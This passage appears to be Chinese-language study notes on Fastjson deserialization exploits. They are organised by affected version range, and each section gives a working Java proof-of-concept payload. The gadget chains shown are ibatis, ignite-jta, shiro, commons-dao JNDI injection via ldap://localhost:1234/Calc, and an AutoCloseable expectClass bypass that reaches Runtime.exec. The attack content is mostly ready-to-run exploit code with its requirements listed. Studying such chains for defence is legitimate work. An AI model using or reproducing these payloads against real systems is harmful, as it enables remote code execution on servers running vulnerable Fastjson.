        String payload = "{\"@type\":\"com.ibatis.sqlmap.engine.transaction.jta.JtaTransactionConfig\",\"properties\": {\"@type\":\"java.util.Properties\",\"UserTransaction\":\"ldap://localhost:1234/Calc\"}}";
        JSON.parse(payload);
    }
}
```

### 限制

- 需要开启autoTypeSupport
- 需要ibatis-sqlmap、javaee组件
- 利用JNDI，受JDK版本限制

### 调试分析

暂无

# 1.2.25-1.2.67

## igniteJta链

### 漏洞分析

禁用黑名单绕过。

### Exp

```java
package Poc;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import java.rmi.server.ExportException;
/*
    需要开启autoTypeSupport
    <dependency>
        <groupId>org.apache.ignite</groupId>
        <artifactId>ignite-jta</artifactId>
        <version>2.8.0</version>
    </dependency>
*/
public class Poc_1_2_67_a {
    public static void main(String[] args) throws ExportException {
        // turn on autoTypeSupport
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "{\"@type\":\"org.apache.ignite.cache.jta.jndi.CacheJndiTmLookup\", \"jndiNames\":[\"ldap://localhost:1234/Calc\"], \"tm\": {\"$ref\":\"$.tm\"}}";
        JSON.parse(payload);
    }
}
```

### 限制

- 需要开启autoTypeSupport
- 需要ignite-jta组件
- 利用JNDI，受JDK版本限制

### 调试分析

暂无

### shiro链

### 漏洞分析

禁用黑名单绕过。

### Exp

```java
package Poc;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import java.rmi.server.ExportException;
/*
    需要开启autoTypeSupport
    <dependency>
        <groupId>org.apache.shiro</groupId>
          <artifactId>shiro-core</artifactId>
        <version>1.2.4</version>
    </dependency>
*/
public class Poc_1_2_67_b {
    public static void main(String[] args) throws ExportException {
        // turn on autoTypeSupport
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "{\"@type\":\"org.apache.shiro.jndi.JndiObjectFactory\",\"resourceName\":\"ldap://localhost:1234/Calc\",\"instance\":{\"$ref\":\"$.instance\"}}";
        JSON.parse(payload);
    }
}
```

### 限制

- 需要开启autoTypeSupport
- 需要shiro组件
- 利用JNDI，受JDK版本限制

### 调试分析

暂无

# 1.2.25-1.2.68

## 漏洞分析

利用expectClass绕过AutoType，不是黑名单绕过，不需要开autoTypeSupport。

## Exp

```java
package Poc;

import com.alibaba.fastjson.JSON;

public class Poc_1_2_68 {
    public static void main(String[] args) throws Exception{
        String payload = "{\"@type\":\"java.lang.AutoCloseable\",\"@type\":\"Poc.VulAutoCloseable\",\"cmd\":\"calc\"}";
        JSON.parse(payload);
    }
}
```

```java
package Poc;

public class VulAutoCloseable implements AutoCloseable{

    public VulAutoCloseable(String cmd) {
        try {
            Runtime.getRuntime().exec(cmd);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    @Override
    public void close() throws Exception {

    }
}
```

## 限制

- 需要在Server端有实现了AutoCloseable的类或者子类

## 调试分析

暂无

# 1.2.25-1.2.83

## 漏洞分析

绕过禁用类黑名单。
利用springboot环境下的commons-dao组件，进行jndi注入。

## Exp

```java
package Poc;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
/*
    需要开启autoTypeSupport
    <parent>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-parent</artifactId>
        <version>2.6.7</version>
        <relativePath/> <!-- lookup parent from repository -->
    </parent>
    <dependency>
        <groupId>com.epam.reportportal</groupId>
        <artifactId>commons-dao</artifactId>
        <version>5.0.0</version>
    </dependency>
*/
public class Poc_1_2_83 {
    public static void main(String[] args) throws Exception{
        // turn on autoTypeSupport
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "{\"@type\": \"com.epam.ta.reportportal.config.DataSourceConfig\",\"metricRegistry\": \"ldap://localhost:1234/Calc\"}";
        JSON.parse(payload);
    }
}
```

## 限制

- 需要开启autoTypeSupport
- 需要springboot环境、commons-dao组件
- 利用jndi执行命令，受JDK版本限制

## 调试分析

暂无

# 小结

挠头，fastjson这么多利用，给我语雀都整卡了= =

# 参考链接

fastjson反序列化 漏洞分析文章
[1.2.48之后的利用@mi1k7ea](http://www.mi1k7ea.com/2021/02/08/Fastjson%E7%B3%BB%E5%88%97%E5%85%AD%E2%80%94%E2%80%941-2-48-1-2-68%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E)
[mi1k7ea师傅的fastjson漏洞分析系列 很详细适合学习](https://www.mi1k7ea.com/archives/)
[su18师傅 比上一个简略](https://su18.org/post/fastjson)
[https://tttang.com/archive/1579/](https://tttang.com/archive/1579/#toc_fastjson)
<https://xz.aliyun.com/t/12096>
**关闭ASM开关，方便进行调试**
<https://blog.csdn.net/qq_45854465/article/details/120960671>
ASM动态加载相关，如何查看内存生成的类的源码
<https://juejin.cn/post/6974566732224528392#heading-6>
<https://blog.csdn.net/wjy160925/article/details/85288569>
toJSONString()方法的源码分析（较浅）
<https://blog.csdn.net/qq_31615049/article/details/85013129>
